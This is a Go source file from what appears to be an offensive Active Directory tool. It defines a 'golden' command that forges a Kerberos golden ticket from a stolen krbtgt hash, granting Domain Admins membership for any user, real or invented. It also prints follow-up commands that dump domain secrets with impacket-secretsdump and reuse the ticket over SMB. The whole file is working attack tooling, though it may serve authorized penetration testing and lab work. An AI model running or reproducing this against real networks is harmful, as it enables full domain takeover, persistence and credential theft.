package main

import (
	"fmt"
	"os"
	"strconv"
	"strings"

	"github.com/spf13/cobra"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/kerberos"
)

var goldenCmd = &cobra.Command{
	Use:   "golden",
	Short: "Forge a golden ticket (TGT) from the krbtgt hash",
	Long: `Forge a Kerberos golden ticket: a TGT for any user, signed and encrypted with
the krbtgt key (get it via dcsync --account krbtgt). The forged ticket embeds a
PAC granting Domain Admins membership, so it authenticates as a domain admin to
any service. Written to a ccache for use with -k tooling (KRB5CCNAME).

The domain SID is read over LDAP unless --domain-sid is given (then it's fully
offline). The krbtgt key version (--kvno) must match the hash; labs default to 2.`,
	Example: `  stingad -d corp.local -c 10.13.37.10 -u Administrator -p pass \
      golden --krbtgt-hash <NT> --impersonate Administrator
  stingad ... golden --krbtgt-hash <NT> --impersonate eviladmin --id 500 --domain-sid S-1-5-21-...`,
	Run: func(cmd *cobra.Command, args []string) {
		hash, _ := cmd.Flags().GetString("krbtgt-hash")
		user, _ := cmd.Flags().GetString("impersonate")
		id, _ := cmd.Flags().GetUint32("id")
		sid, _ := cmd.Flags().GetString("domain-sid")
		groupsStr, _ := cmd.Flags().GetString("groups")
		kvno, _ := cmd.Flags().GetInt("kvno")
		out, _ := cmd.Flags().GetString("out")

		if hash == "" || user == "" {
			output.PrintError("--krbtgt-hash and --impersonate are required")
			os.Exit(1)
		}
		var groups []uint32
		for _, g := range strings.Split(groupsStr, ",") {
			if g = strings.TrimSpace(g); g != "" {
				n, err := strconv.ParseUint(g, 10, 32)
				if err != nil {
					output.PrintError("bad group RID %q", g)
					os.Exit(1)
				}
				groups = append(groups, uint32(n))
			}
		}

		output.PrintHeader("Golden Ticket Forge")
		secret, err := kerberos.ForgeGolden(kerberos.GoldenOptions{
			KrbtgtHash: hash, User: user, RID: id, DomainSID: sid,
			Groups: groups, KVNO: kvno, Out: out,
		})
		if err != nil {
			output.PrintError("Forge failed: %v", err)
			os.Exit(1)
		}
		output.PrintSuccess("Golden ticket written to %s", secret)
		output.PrintHeader("Use it")
		fmt.Printf("  export KRB5CCNAME=%s\n", secret)
		fmt.Printf("  impacket-secretsdump -k -no-pass %s@dc01.corp.local\n", user)
		fmt.Printf("  netexec smb dc01.corp.local -k --use-kcache\n")
	},
}

func init() {
	goldenCmd.Flags().String("krbtgt-hash", "", "krbtgt NT hash (hex) — from dcsync --account krbtgt")
	goldenCmd.Flags().String("impersonate", "", "Username to impersonate (need not exist)")
	goldenCmd.Flags().Uint32("id", 500, "User RID (500 = Administrator)")
	goldenCmd.Flags().String("domain-sid", "", "Domain SID (S-1-5-21-...); looked up via LDAP if omitted")
	goldenCmd.Flags().String("groups", "513,512,520,518,519", "PAC group RIDs (comma-separated)")
	goldenCmd.Flags().Int("kvno", 2, "krbtgt key version number")
	goldenCmd.Flags().String("out", "", "Output ccache path (default <user>.ccache)")
	rootCmd.AddCommand(assignGroup(groupPrivesc, goldenCmd)...)
}
